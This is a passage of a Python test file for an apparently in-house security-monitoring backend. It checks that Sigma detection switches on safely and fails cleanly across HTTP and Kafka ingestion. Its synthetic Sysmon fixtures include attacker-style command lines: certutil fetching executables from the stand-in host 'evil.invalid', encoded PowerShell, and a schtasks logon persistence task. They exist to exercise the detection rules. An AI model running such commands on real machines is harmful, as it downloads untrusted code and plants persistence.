"""
AutoSOC Day 40 Tests — Controlled Sigma Runtime Activation & Failure Isolation

Verifies DJ's Day 40 guarded runtime activation milestone across both HTTP
(`POST /api/v1/events/ingest`) and Kafka (`KafkaIngestionBridge`) ingestion paths:
  1. Sigma runtime remains disabled by default (`SIGMA_DETECTION_ENABLED=False`, hooks=None).
  2. Integrated 21-rule Sigma catalog loads cleanly only when explicitly enabled.
  3. Activation fails safely (ingestion stays operational) on invalid configuration,
     strict invalid-rule validation failures, zero usable rules, or engine init errors.
  4. Runtime detection hook initialization is cached per-app without per-request YAML parsing
     and automatically clears upon configuration rollback (`SIGMA_DETECTION_ENABLED=False`).
  5. Evaluation exceptions and detection persistence failures (DB / IntegrityError /
     DetectionResultPersistenceError) roll back cleanly without dropping accepted HTTP events
     (HTTP 201) or mis-acknowledging/losing Kafka messages.
  6. Duplicate event replays preserve idempotency (`409 Conflict` / `duplicate_idempotent` /
     `possible_duplicate=True` exclusion / `uq_detection_results_event_detector`).
  7. Detection results persisted at runtime remain sanitized (no raw payloads, secrets,
     internal paths, `behavioral`, or `temporal.time_since_last_event_from_host`).
  8. Live PostgreSQL + Redis + Kafka runtime activation, queryability via Day 39 HTTP APIs,
     and clean rollback verification.
"""

import asyncio
from datetime import datetime, timedelta, timezone
import inspect
import json
import logging
from pathlib import Path
import sys
from typing import Any, Dict, List, Optional
from unittest.mock import patch
from uuid import uuid4

from fastapi.testclient import TestClient
import pytest
from sqlalchemy import delete, select, text
from sqlalchemy.exc import OperationalError
from sqlalchemy.ext.asyncio import AsyncSession, async_sessionmaker, create_async_engine
from sqlalchemy.pool import NullPool

BACKEND_ROOT = Path(__file__).resolve().parents[1]
if str(BACKEND_ROOT) not in sys.path:
    sys.path.insert(0, str(BACKEND_ROOT))

from main import create_app  # noqa: E402
from app.core.config import Settings, settings  # noqa: E402
from app.db.session import (  # noqa: E402
    _init_db_schema,
    close_db,
    engine as global_db_engine,
    get_db,
)
from app.detection.models import DetectionResultRecord  # noqa: E402
from app.detection.result_service import DetectionResultPipelineService  # noqa: E402
from app.detection.results_repository import (  # noqa: E402
    DetectionResultPersistenceError,
    query_detection_results,
)
from app.detection.sigma_config import DEFAULT_RULES_DIR  # noqa: E402
from app.detection.sigma_factory import (  # noqa: E402
    create_sigma_engine_bundle,
    load_sigma_rules_from_config,
    resolve_runtime_detection_hook,
    resolve_safe_runtime_detection_hook,
)
from app.events.ingestion_service import IngestionService  # noqa: E402
from app.events.kafka_bridge import KafkaIngestionBridge, kafka_ingestion_bridge  # noqa: E402
from app.events.kafka_contract import (  # noqa: E402
    KafkaCorrelationMetadata,
    KafkaTopic,
    PipelineFailureStage,
    RawKafkaMessageContract,
    build_kafka_message_key,
)
from app.events.models import EventEnrichment, NormalizedEvent, RawEventEnvelope  # noqa: E402
from app.events.normalization_service import NormalizationService  # noqa: E402
from app.events.schemas import IngestionEnvelope  # noqa: E402
from app.events.validation import compute_raw_hash  # noqa: E402
from app.services.kafka_client import KafkaService  # noqa: E402
from app.services.redis_client import RedisService, build_raw_hash_dedup_key  # noqa: E402
from tests.test_day34_redis_kafka_runtime import (  # noqa: E402
    FakeKafkaConsumer,
    FakeKafkaMessage,
    RecordingKafkaProducer,
)
from tests.test_day36_detection_results_foundation import InMemoryDetectionResultsSession  # noqa: E402

_LIVE_SENSOR_PREFIX = "day40-dj-live-"


def _recent_utc_iso(offset_seconds: int = 0) -> str:
    dt = datetime.now(timezone.utc) - timedelta(minutes=2) + timedelta(seconds=offset_seconds)
    return dt.strftime("%Y-%m-%dT%H:%M:%S.000Z")


def _make_sysmon_ps_envelope(
    sensor_tag: str = "day40-test",
    *,
    command_line: str = "powershell.exe -NoP -EncodedCommand SQBFAFgA -Headers 'Authorization: Bearer day40-http-secret-123'",
    image: str = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
    ingestion_id: Optional[str] = None,
) -> Dict[str, Any]:
    event_ts = _recent_utc_iso(0)
    ingest_ts = _recent_utc_iso(1)
    raw_xml = (
        "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
        "<System><Provider Name='Microsoft-Windows-Sysmon'/><EventID>1</EventID>"
        f"<EventRecordID>4001</EventRecordID><TimeCreated SystemTime='{event_ts}'/>"
        "<Computer>wkst-day40-01.corp.local</Computer></System><EventData>"
        "<Data Name='User'>CORP\\alice</Data>"
        f"<Data Name='Image'>{image}</Data>"
        f"<Data Name='CommandLine'>{command_line}</Data>"
        "<Data Name='ParentImage'>C:\\Windows\\explorer.exe</Data>"
        "<Data Name='ProcessId'>4012</Data>"
        "<Data Name='ParentProcessId'>1020</Data>"
        "</EventData></Event>"
    )
    return {
        "ingestion_id": ingestion_id or str(uuid4()),
        "source_type": "sysmon",
        "sensor_id": sensor_tag,
        "ingest_time": ingest_ts,
        "raw_hash": compute_raw_hash(raw_xml),
        "raw_payload": raw_xml,
    }


def _make_benign_suricata_envelope(sensor_tag: str = "day40-benign") -> Dict[str, Any]:
    event_ts = _recent_utc_iso(0)
    ingest_ts = _recent_utc_iso(1)
    payload = json.dumps(
        {
            "timestamp": event_ts,
            "event_type": "alert",
            "host": "sur-day40-benign",
            "src_ip": "10.0.1.15",
            "dest_ip": "93.184.216.34",
            "alert": {"severity": 1, "signature": "Normal Keepalive Day40"},
        }
    )
    return {
        "ingestion_id": str(uuid4()),
        "source_type": "suricata",
        "sensor_id": sensor_tag,
        "ingest_time": ingest_ts,
        "raw_hash": compute_raw_hash(payload),
        "raw_payload": payload,
    }


class _InMemorySessionFactory:
    def __init__(self, session: InMemoryDetectionResultsSession) -> None:
        self._session = session

    def __call__(self) -> "_InMemorySessionCtx":
        return _InMemorySessionCtx(self._session)


class _InMemorySessionCtx:
    def __init__(self, session: InMemoryDetectionResultsSession) -> None:
        self._session = session

    async def __aenter__(self) -> InMemoryDetectionResultsSession:
        return self._session

    async def __aexit__(self, exc_type: Any, exc: Any, tb: Any) -> bool:
        return False


def _isolated_http_app(session: InMemoryDetectionResultsSession) -> Any:
    app = create_app()

    async def _override_db():
        yield session

    app.dependency_overrides[get_db] = _override_db
    return app


def test_day40_sigma_disabled_by_default_and_no_runtime_hook_injected() -> None:
    default_settings = Settings(_env_file=None)
    assert default_settings.SIGMA_DETECTION_ENABLED is False
    assert settings.SIGMA_DETECTION_ENABLED is False

    # Confirm combined 31-rule catalog loads cleanly via read-only config while runtime remains inert
    report = load_sigma_rules_from_config(default_settings.build_sigma_config())
    assert report.loaded_count >= 31
    assert report.issue_count == 0

    assert resolve_runtime_detection_hook(default_settings) is None
    assert resolve_safe_runtime_detection_hook(default_settings) is None
    assert create_sigma_engine_bundle(default_settings).enabled is False
    assert (
        inspect.signature(IngestionService.ingest_envelope).parameters["detection_hook"].default
        is None
    )
    assert (
        inspect.signature(KafkaIngestionBridge.__init__).parameters["detection_hook"].default
        is None
    )
    assert kafka_ingestion_bridge._detection_hook is None

    session = InMemoryDetectionResultsSession()
    app = _isolated_http_app(session)
    with patch("app.core.lifespan.init_db", return_value=True), patch(
        "app.core.lifespan.close_db", return_value=None
    ):
        with TestClient(app) as client:
            assert kafka_ingestion_bridge._detection_hook is None
            assert getattr(client.app.state, "_sigma_runtime_hook", None) is None

            st = client.get("/api/v1/detections/rules/sigma/status")
            assert st.status_code == 200
            st_body = st.json()
            assert st_body["runtime_enabled"] is False
            assert st_body["status"] == "disabled"
            assert st_body["loaded_rules_count"] == report.loaded_count
            assert st_body["http_ingestion_hook_active"] is False
            assert st_body["kafka_ingestion_hook_active"] is False

            r = client.post("/api/v1/events/ingest", json=_make_sysmon_ps_envelope())
            assert r.status_code == 201
            assert r.json()["normalization_status"] == "normalized"
            assert session.detection_result_rows == []

    async def _check_kafka_disabled() -> None:
        bridge = KafkaIngestionBridge(
            kafka=KafkaService(producer_factory=lambda _c: RecordingKafkaProducer()),
            ingestion_service=IngestionService(dedup_cache=RedisService()),
            session_factory=_InMemorySessionFactory(session),
        )
        assert bridge._detection_hook is None
        consumer = FakeKafkaConsumer()
        out = await bridge.process_message(
            FakeKafkaMessage(
                topic=KafkaTopic.RAW_SYSMON.value,
                value=json.dumps(_make_sysmon_ps_envelope("day40-kafka-disabled")).encode("utf-8"),
            ),
            consumer=consumer,
        )
        assert out.outcome == "persisted"
        assert out.committed is True
        assert session.detection_result_rows == []

    asyncio.run(_check_kafka_disabled())


def test_day40_enabled_with_valid_rules_initializes_and_detects_via_http_and_kafka(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    session = InMemoryDetectionResultsSession()
    load_calls = 0
    orig_loader = load_sigma_rules_from_config

    def _counting_loader(*args: Any, **kwargs: Any) -> Any:
        nonlocal load_calls
        load_calls += 1
        return orig_loader(*args, **kwargs)

    monkeypatch.setattr(settings, "SIGMA_DETECTION_ENABLED", True)
    monkeypatch.setattr("app.detection.sigma_factory.load_sigma_rules_from_config", _counting_loader)

    app = _isolated_http_app(session)
    with patch("app.core.lifespan.init_db", return_value=True), patch(
        "app.core.lifespan.close_db", return_value=None
    ):
        with TestClient(app) as client:
            assert isinstance(kafka_ingestion_bridge._detection_hook, DetectionResultPipelineService)
            assert isinstance(
                getattr(client.app.state, "_sigma_runtime_hook", None),
                DetectionResultPipelineService,
            )
            init_loads = load_calls
            assert init_loads == 1

            st_resp = client.get("/api/v1/detections/rules/sigma/status")
            assert st_resp.status_code == 200
            st = st_resp.json()
            assert st["runtime_enabled"] is True
            assert st["engine_available"] is True
            assert st["status"] == "ready"
            assert st["loaded_rules_count"] >= 31
            assert (
                client.get("/api/v1/detections/rules/sigma").json()["total"]
                == st["loaded_rules_count"]
            )
            assert st["http_ingestion_hook_active"] is True
            assert st["kafka_ingestion_hook_active"] is True

            # Matching HTTP event creates sanitized DetectionResultRecord and reuses cached hook
            r1 = client.post("/api/v1/events/ingest", json=_make_sysmon_ps_envelope("day40-http-ps"))
            assert r1.status_code == 201
            assert r1.json()["normalization_status"] == "normalized"
            assert len(session.detection_result_rows) >= 1
            assert load_calls == init_loads  # Not reparsed per request

            # Integrated Day 40 Batch 2 rule (T1053.005 schtasks) evaluates cleanly under runtime hook
            r_batch2 = client.post(
                "/api/v1/events/ingest",
                json=_make_sysmon_ps_envelope(
                    "day40-http-batch2",
                    image=r"C:\Windows\System32\schtasks.exe",
                    command_line='schtasks.exe /create /tn "Day40Batch2" /tr "powershell.exe -NoP -File C:\\Users\\Public\\p.ps1" /sc onlogon',
                ),
            )
            assert r_batch2.status_code == 201
            batch2_ev_id = r_batch2.json()["event_id"]
            assert any(
                row.source_event_id == batch2_ev_id
                and row.detector_id == "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d4009"
                and "T1053.005" in row.mitre_techniques
                for row in session.detection_result_rows
            )
            assert load_calls == init_loads

            # Second request with benign payload still reuses cached hook and emits zero matches
            before_count = len(session.detection_result_rows)
            r2 = client.post("/api/v1/events/ingest", json=_make_benign_suricata_envelope())
            assert r2.status_code == 201
            assert len(session.detection_result_rows) == before_count
            assert load_calls == init_loads

            # Verify stored results obey sanitization and feature namespace contracts
            res_api = client.get("/api/v1/detections/results")
            assert res_api.status_code == 200
            body = res_api.json()
            assert body["count"] >= 1
            serialized = json.dumps(body)
            assert "day40-http-secret-123" not in serialized
            assert str(DEFAULT_RULES_DIR) not in serialized
            for item in body["items"]:
                assert "raw_payload" not in item
                assert "raw_event" not in item
                assert isinstance(item["rule_metadata"], dict) and item["rule_metadata"]
                assert isinstance(item["explanation_data"], dict) and item["explanation_data"]
                snap = item["feature_snapshot"]
                assert snap is not None
                assert "behavioral" not in snap
                assert "time_since_last_event_from_host" not in (snap.get("temporal") or {})

            # Kafka bridge using the startup-injected hook evaluates and persists matching event
            async def _run_kafka_match() -> None:
                bridge = KafkaIngestionBridge(
                    kafka=KafkaService(producer_factory=lambda _c: RecordingKafkaProducer()),
                    ingestion_service=IngestionService(dedup_cache=RedisService()),
                    detection_hook=kafka_ingestion_bridge._detection_hook,
                    session_factory=_InMemorySessionFactory(session),
                )
                consumer = FakeKafkaConsumer()
                lolbin_env = _make_sysmon_ps_envelope(
                    "day40-kafka-lolbin",
                    image=r"C:\Windows\System32\certutil.exe",
                    command_line="certutil.exe -urlcache -split -f http://evil.invalid/tool.exe C:\\Users\\Public\\t.exe --api-key=day40-kafka-secret",
                )
                out = await bridge.process_message(
                    FakeKafkaMessage(
                        topic=KafkaTopic.RAW_SYSMON.value,
                        value=json.dumps(lolbin_env).encode("utf-8"),
                    ),
                    consumer=consumer,
                )
                assert out.outcome == "persisted"
                assert out.committed is True
                assert out.event_id is not None
                matching = [
                    row for row in session.detection_result_rows if row.source_event_id == out.event_id
                ]
                assert len(matching) >= 1
                assert "day40-kafka-secret" not in json.dumps(
                    [r.evidence for r in matching] + [r.matched_indicators for r in matching]
                )

            asyncio.run(_run_kafka_match())

    # Lifespan exit resets live global hook cleanly back to None
    assert kafka_ingestion_bridge._detection_hook is None


def test_day40_invalid_config_invalid_rules_and_engine_init_failure_keep_ingestion_operational(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    caplog: pytest.LogCaptureFixture,
) -> None:
    caplog.set_level(logging.WARNING, logger="autosoc")
    trusted = tmp_path / "trusted"
    rules = trusted / "rules"
    trusted.mkdir()
    rules.mkdir()
    (rules / "01_broken.yml").write_text("title: [broken-yaml", encoding="utf-8")

    # A. Strict policy rejects invalid rules cleanly (runtime hook stays None; ingestion unaffected)
    strict_settings = Settings(
        _env_file=None,
        SIGMA_DETECTION_ENABLED=True,
        SIGMA_TRUSTED_ROOT=str(trusted),
        SIGMA_RULES_DIR=str(rules),
        SIGMA_FAIL_ON_INVALID_RULES=True,
    )
    assert resolve_safe_runtime_detection_hook(strict_settings) is None
    assert str(trusted) not in caplog.text

    # Non-strict with ZERO valid rules and loader issues also refuses silent activation
    all_bad_non_strict = Settings(
        _env_file=None,
        SIGMA_DETECTION_ENABLED=True,
        SIGMA_TRUSTED_ROOT=str(trusted),
        SIGMA_RULES_DIR=str(rules),
        SIGMA_FAIL_ON_INVALID_RULES=False,
    )
    assert resolve_safe_runtime_detection_hook(all_bad_non_strict) is None

    # Non-strict with 1 valid + 1 malformed rule loads only the valid rule cleanly
    (rules / "02_valid.yml").write_text(
        """title: Day40 Valid Test Rule
id: 70000000-0000-4000-8000-000000000001
status: experimental
level: high
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    CommandLine|contains: "-EncodedCommand"
  condition: selection
tags:
  - attack.execution
  - attack.t1059.001
""",
        encoding="utf-8",
    )
    partial_hook = resolve_safe_runtime_detection_hook(all_bad_non_strict)
    assert partial_hook is not None
    assert len(partial_hook._detector.rules) == 1  # type: ignore[union-attr]

    # B. Invalid config (untrusted/missing directory or non-bool enabled) returns None safely
    bad_dir_settings = Settings.model_construct(
        SIGMA_DETECTION_ENABLED=True,
        SIGMA_TRUSTED_ROOT=str(trusted),
        SIGMA_RULES_DIR="../escape",
        SIGMA_RULE_EXTENSIONS=".yml,.yaml",
        SIGMA_MAX_RULES=64,
        SIGMA_MAX_RULE_BYTES=65_536,
        SIGMA_FAIL_ON_INVALID_RULES=False,
    )
    assert resolve_safe_runtime_detection_hook(bad_dir_settings) is None
    assert "../escape" not in caplog.text

    bad_bool_settings = Settings.model_construct(
        SIGMA_DETECTION_ENABLED="not_a_bool",
        SIGMA_TRUSTED_ROOT=str(trusted),
        SIGMA_RULES_DIR=str(rules),
        SIGMA_RULE_EXTENSIONS=".yml,.yaml",
        SIGMA_MAX_RULES=64,
        SIGMA_MAX_RULE_BYTES=65_536,
        SIGMA_FAIL_ON_INVALID_RULES=False,
    )
    assert resolve_safe_runtime_detection_hook(bad_bool_settings) is None

    # C. Engine initialization failure does not break lifespan, HTTP /ingest, or Kafka bridge
    session = InMemoryDetectionResultsSession()
    monkeypatch.setattr(settings, "SIGMA_DETECTION_ENABLED", True)

    def _boom_engine(*args: Any, **kwargs: Any) -> Any:
        raise RuntimeError(f"SecretInitLeak /opt/internal/secret.key")

    monkeypatch.setattr("app.detection.sigma_factory.SigmaDetectionEngine", _boom_engine)

    app = _isolated_http_app(session)
    with patch("app.core.lifespan.init_db", return_value=True), patch(
        "app.core.lifespan.close_db", return_value=None
    ):
        with TestClient(app) as client:
            assert kafka_ingestion_bridge._detection_hook is None
            assert getattr(client.app.state, "_sigma_runtime_hook", None) is None

            r = client.post("/api/v1/events/ingest", json=_make_sysmon_ps_envelope())
            assert r.status_code == 201
            assert r.json()["normalization_status"] == "normalized"
            assert session.detection_result_rows == []

            st = client.get("/api/v1/detections/rules/sigma/status")
            assert st.status_code == 200
            st_json = st.json()
            assert st_json["http_ingestion_hook_active"] is False
            assert st_json["kafka_ingestion_hook_active"] is False

    assert "SecretInitLeak" not in caplog.text
    assert "/opt/internal/secret.key" not in caplog.text


def test_day40_eval_and_persistence_exceptions_isolated_in_http_and_kafka(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    session = InMemoryDetectionResultsSession()
    monkeypatch.setattr(settings, "SIGMA_DETECTION_ENABLED", True)

    app = _isolated_http_app(session)

    # 1. Evaluation exception in runtime detector never fails HTTP 201 ingestion
    async def _eval_boom(*args: Any, **kwargs: Any) -> Any:
        raise RuntimeError("SigmaEvaluateBoom")

    monkeypatch.setattr("app.detection.sigma_engine.SigmaDetectionEngine.evaluate", _eval_boom)
    client = TestClient(app, raise_server_exceptions=False)
    r_eval_fail = client.post("/api/v1/events/ingest", json=_make_sysmon_ps_envelope("day40-eval-err"))
    assert r_eval_fail.status_code == 201
    assert r_eval_fail.json()["normalization_status"] == "normalized"
    assert len(session.raw_rows) == 1
    assert len(session.normalized_rows) == 1
    assert session.detection_result_rows == []
    assert "SigmaEvaluateBoom" not in r_eval_fail.text

    # 2. Kafka bridge with failing evaluator commits offset cleanly and preserves raw + normalized
    async def _kafka_failures() -> None:
        bridge = KafkaIngestionBridge(
            kafka=KafkaService(producer_factory=lambda _c: RecordingKafkaProducer()),
            ingestion_service=IngestionService(dedup_cache=RedisService()),
            detection_hook=getattr(app.state, "_sigma_runtime_hook", None)
            or resolve_safe_runtime_detection_hook(settings),
            session_factory=_InMemorySessionFactory(session),
        )
        consumer = FakeKafkaConsumer()
        out1 = await bridge.process_message(
            FakeKafkaMessage(
                topic=KafkaTopic.RAW_SYSMON.value,
                value=json.dumps(_make_sysmon_ps_envelope("day40-k-eval-err")).encode("utf-8"),
            ),
            consumer=consumer,
        )
        assert out1.outcome == "persisted"
        assert out1.committed is True
        assert len(consumer.committed_messages) == 1
        assert len(session.raw_rows) == 2
        assert len(session.normalized_rows) == 2

    asyncio.run(_kafka_failures())

    # 3. Persistence failure inside detection hook rolls back detection transaction cleanly
    #    without losing accepted HTTP/Kafka events or disrupting subsequent messages
    monkeypatch.undo()
    monkeypatch.setattr(settings, "SIGMA_DETECTION_ENABLED", True)
    session2 = InMemoryDetectionResultsSession()
    app2 = _isolated_http_app(session2)

    async def _persist_fail(*args: Any, **kwargs: Any) -> Any:
        raise DetectionResultPersistenceError("Simulated PG detection write error")

    monkeypatch.setattr(
        "app.detection.result_service.persist_detection_results_batch",
        _persist_fail,
    )
    client2 = TestClient(app2, raise_server_exceptions=False)
    r_pers_fail = client2.post(
        "/api/v1/events/ingest", json=_make_sysmon_ps_envelope("day40-http-persist-err")
    )
    assert r_pers_fail.status_code == 201
    assert r_pers_fail.json()["normalization_status"] == "normalized"
    assert len(session2.raw_rows) == 1
    assert len(session2.normalized_rows) == 1
    assert session2.detection_result_rows == []

    async def _kafka_persist_fail_and_recovery() -> None:
        hook = resolve_safe_runtime_detection_hook(settings)
        assert hook is not None
        bridge = KafkaIngestionBridge(
            kafka=KafkaService(producer_factory=lambda _c: RecordingKafkaProducer()),
            ingestion_service=IngestionService(dedup_cache=RedisService()),
            detection_hook=hook,
            session_factory=_InMemorySessionFactory(session2),
        )
        consumer = FakeKafkaConsumer()
        out_fail = await bridge.process_message(
            FakeKafkaMessage(
                topic=KafkaTopic.RAW_SYSMON.value,
                value=json.dumps(_make_sysmon_ps_envelope("day40-k-persist-err")).encode("utf-8"),
            ),
            consumer=consumer,
        )
        assert out_fail.outcome == "persisted"
        assert out_fail.committed is True
        assert len(session2.raw_rows) == 2
        assert len(session2.normalized_rows) == 2
        assert session2.detection_result_rows == []

        # Broker commit error still reports failed_no_commit accurately
        class _FailingCommitConsumer(FakeKafkaConsumer):
            def commit(self, *args: Any, **kwargs: Any) -> None:
                raise OperationalError("commit", {}, Exception("broker timeout"))

        failing_consumer = _FailingCommitConsumer()
        out_nocommit = await bridge.process_message(
            FakeKafkaMessage(
                topic=KafkaTopic.RAW_SYSMON.value,
                value=json.dumps(_make_sysmon_ps_envelope("day40-k-nocommit")).encode("utf-8"),
            ),
            consumer=failing_consumer,
        )
        assert out_nocommit.committed is False
        assert out_nocommit.outcome == "failed_no_commit"

    asyncio.run(_kafka_persist_fail_and_recovery())


def test_day40_duplicate_idempotency_and_config_rollback_restores_disabled_state(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    session = InMemoryDetectionResultsSession()
    monkeypatch.setattr(settings, "SIGMA_DETECTION_ENABLED", True)
    app = _isolated_http_app(session)

    with patch("app.core.lifespan.init_db", return_value=True), patch(
        "app.core.lifespan.close_db", return_value=None
    ):
        with TestClient(app) as client:
            env1 = _make_sysmon_ps_envelope("day40-dup-http")
            r1 = client.post("/api/v1/events/ingest", json=env1)
            assert r1.status_code == 201
            created_after_first = len(session.detection_result_rows)
            assert created_after_first >= 1

            # 1. Exact same ingestion_id -> 409 Conflict, no duplicate detection rows
            r_dup_id = client.post("/api/v1/events/ingest", json=env1)
            assert r_dup_id.status_code == 409
            assert len(session.detection_result_rows) == created_after_first

            # 2. New ingestion_id, identical raw_payload -> raw possible_duplicate=True -> 0 new detections
            env_same_raw = dict(env1)
            env_same_raw["ingestion_id"] = str(uuid4())
            r_dup_raw = client.post("/api/v1/events/ingest", json=env_same_raw)
            assert r_dup_raw.status_code == 201
            assert r_dup_raw.json()["possible_duplicate"] is True
            assert len(session.detection_result_rows) == created_after_first

            # 3. Kafka replay of same ingestion_id & same raw_hash preserve zero duplicate detections
            async def _run_kafka_dups() -> None:
                bridge = KafkaIngestionBridge(
                    kafka=KafkaService(producer_factory=lambda _c: RecordingKafkaProducer()),
                    ingestion_service=IngestionService(dedup_cache=RedisService()),
                    detection_hook=kafka_ingestion_bridge._detection_hook,
                    session_factory=_InMemorySessionFactory(session),
                )
                consumer = FakeKafkaConsumer()
                k_env = _make_sysmon_ps_envelope(
                    "day40-dup-kafka",
                    command_line="powershell.exe -NoP -EncodedCommand SQBFAFgAIAAoACkA -Computer wkst-kafka-02",
                )
                out1 = await bridge.process_message(
                    FakeKafkaMessage(
                        topic=KafkaTopic.RAW_SYSMON.value,
                        value=json.dumps(k_env).encode("utf-8"),
                    ),
                    consumer=consumer,
                )
                assert out1.outcome == "persisted" and out1.committed is True
                count_after_k1 = len(session.detection_result_rows)
                assert count_after_k1 > created_after_first

                # Exact ingestion_id replay
                out_k_dup_id = await bridge.process_message(
                    FakeKafkaMessage(
                        topic=KafkaTopic.RAW_SYSMON.value,
                        value=json.dumps(k_env).encode("utf-8"),
                    ),
                    consumer=consumer,
                )
                assert out_k_dup_id.outcome == "duplicate_idempotent"
                assert out_k_dup_id.committed is True
                assert len(session.detection_result_rows) == count_after_k1

                # Different ingestion_id, same raw_hash
                k_same_raw = dict(k_env)
                k_same_raw["ingestion_id"] = str(uuid4())
                out_k_dup_raw = await bridge.process_message(
                    FakeKafkaMessage(
                        topic=KafkaTopic.RAW_SYSMON.value,
                        value=json.dumps(k_same_raw).encode("utf-8"),
                    ),
                    consumer=consumer,
                )
                assert out_k_dup_raw.outcome == "persisted"
                assert out_k_dup_raw.committed is True
                assert len(session.detection_result_rows) == count_after_k1

                # Direct re-evaluation on identical NormalizedEvent resolves via unique constraint
                norm_target = session.normalized_rows[-2]
                replay = await kafka_ingestion_bridge._detection_hook.process_normalized_event(
                    session, norm_target
                )
                assert replay["created"] == 0
                assert replay["deduplicated"] >= 1
                assert len(session.detection_result_rows) == count_after_k1

            asyncio.run(_run_kafka_dups())

            # 4. Rollback via SIGMA_DETECTION_ENABLED=False immediately restores disabled path
            before_rollback = len(session.detection_result_rows)
            monkeypatch.setattr(settings, "SIGMA_DETECTION_ENABLED", False)

            r_after_rb = client.post("/api/v1/events/ingest", json=_make_sysmon_ps_envelope("day40-rb-http"))
            assert r_after_rb.status_code == 201
            assert len(session.detection_result_rows) == before_rollback
            assert getattr(client.app.state, "_sigma_runtime_hook", None) is None

            assert kafka_ingestion_bridge.refresh_runtime_detection_hook(settings) is None
            assert kafka_ingestion_bridge._detection_hook is None

            st_rb = client.get("/api/v1/detections/rules/sigma/status").json()
            assert st_rb["runtime_enabled"] is False
            assert st_rb["status"] == "disabled"
            assert st_rb["http_ingestion_hook_active"] is False
            assert st_rb["kafka_ingestion_hook_active"] is False


def test_day40_live_postgres_and_kafka_runtime_activation_e2e(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    pg_uri = settings.async_database_uri
    if not pg_uri.startswith("postgresql+asyncpg://"):
        pytest.skip(f"PostgreSQL backend not active: {pg_uri}")

    async def _cleanup(pg_fac: async_sessionmaker[AsyncSession]) -> None:
        async with pg_fac() as s:
            subq_ev = select(NormalizedEvent.event_id).where(
                NormalizedEvent.sensor_id.like(f"{_LIVE_SENSOR_PREFIX}%")
            )
            await s.execute(
                delete(DetectionResultRecord).where(
                    DetectionResultRecord.source_event_id.in_(subq_ev)
                )
            )
            subq_ing = select(RawEventEnvelope.ingestion_id).where(
                RawEventEnvelope.sensor_id.like(f"{_LIVE_SENSOR_PREFIX}%")
            )
            await s.execute(
                delete(EventEnrichment).where(EventEnrichment.ingestion_id.in_(subq_ing))
            )
            await s.execute(
                delete(NormalizedEvent).where(
                    NormalizedEvent.sensor_id.like(f"{_LIVE_SENSOR_PREFIX}%")
                )
            )
            await s.execute(
                delete(RawEventEnvelope).where(
                    RawEventEnvelope.sensor_id.like(f"{_LIVE_SENSOR_PREFIX}%")
                )
            )
            await s.commit()

    async def _run() -> None:
        pg_engine = create_async_engine(pg_uri, poolclass=NullPool)
        pg_fac = async_sessionmaker(
            pg_engine, class_=AsyncSession, expire_on_commit=False, autoflush=False
        )
        live_redis = RedisService()
        live_kafka = KafkaService()
        consumer = None
        e2e_topic: Optional[str] = None
        redis_keys: List[str] = []

        try:
            try:
                global_db_engine.sync_engine.dispose(close=False)
                try:
                    await asyncio.wait_for(_init_db_schema(), timeout=15.0)
                finally:
                    await close_db()
                    await global_db_engine.dispose()
                async with pg_fac() as s:
                    await s.execute(text("SELECT 1"))
            except Exception as exc:
                pytest.skip(f"Live PostgreSQL unavailable for Day 40 E2E: {exc}")
                return

            await live_redis.connect()
            await live_kafka.connect()
            await _cleanup(pg_fac)

            monkeypatch.setattr(settings, "SIGMA_DETECTION_ENABLED", True)

            # A. Live HTTP POST /api/v1/events/ingest -> PostgreSQL detection_results -> GET /api/v1/detections/results
            live_app = create_app()

            async def _override_pg():
                async with pg_fac() as s:
                    yield s

            live_app.dependency_overrides[get_db] = _override_pg
            client = TestClient(live_app, raise_server_exceptions=False)

            http_env = _make_sysmon_ps_envelope(
                f"{_LIVE_SENSOR_PREFIX}http",
                command_line="powershell.exe -NoP -EncodedCommand SQBFAFgAIAAoACkA --token=day40-live-pg-secret",
            )
            redis_keys.append(build_raw_hash_dedup_key(http_env["raw_hash"]))
            r_ing = client.post("/api/v1/events/ingest", json=http_env)
            assert r_ing.status_code == 201
            http_ev_id = r_ing.json()["event_id"]
            assert http_ev_id is not None

            async with pg_fac() as s:
                pg_rows, pg_total = await query_detection_results(s, source_event_id=http_ev_id)
                assert pg_total >= 1
                assert any("T1059.001" in row.mitre_techniques for row in pg_rows)

            r_list = client.get(f"/api/v1/detections/results?source_event_id={http_ev_id}")
            assert r_list.status_code == 200
            list_body = r_list.json()
            assert list_body["total"] >= 1
            assert "day40-live-pg-secret" not in r_list.text
            assert str(DEFAULT_RULES_DIR) not in r_list.text

            # B. Live Kafka broker -> KafkaIngestionBridge with guarded hook -> PostgreSQL detection_results
            e2e_topic = f"autosoc.test.day40.{uuid4().hex[:8]}"
            if live_kafka.admin is not None:
                await live_kafka.ensure_topics([e2e_topic], timeout_seconds=10.0)
                k_env = _make_sysmon_ps_envelope(
                    f"{_LIVE_SENSOR_PREFIX}kafka",
                    image=r"C:\Windows\System32\certutil.exe",
                    command_line="certutil.exe -urlcache -split -f http://evil.invalid/stage.exe C:\\Users\\Public\\stage.exe",
                )
                redis_keys.append(build_raw_hash_dedup_key(k_env["raw_hash"]))
                env_model = IngestionEnvelope(**k_env)
                contract = RawKafkaMessageContract(
                    topic=KafkaTopic.RAW_SYSMON,
                    partition_key=build_kafka_message_key(
                        sensor_id=env_model.sensor_id,
                        source_type=env_model.source_type.value,
                        raw_hash=env_model.raw_hash,
                        ingestion_id=env_model.ingestion_id,
                    ),
                    envelope=env_model,
                    correlation=KafkaCorrelationMetadata(
                        correlation_id=f"day40live{uuid4().hex[:12]}",
                        ingestion_id=env_model.ingestion_id,
                        source_type=env_model.source_type.value,
                        sensor_id=env_model.sensor_id,
                        raw_hash=env_model.raw_hash,
                        ingest_time=env_model.ingest_time,
                        pipeline_stage=PipelineFailureStage.INGESTION,
                    ),
                )
                group_id = f"day40-live-test-{uuid4().hex[:8]}"
                consumer = await asyncio.to_thread(
                    live_kafka.create_consumer, group_id=group_id, auto_offset_reset="earliest"
                )
                await asyncio.to_thread(consumer.subscribe, [e2e_topic])
                for _ in range(30):
                    await asyncio.to_thread(consumer.poll, 0.25)
                    assigned = await asyncio.to_thread(consumer.assignment)
                    if assigned:
                        break

                await live_kafka.produce_message(
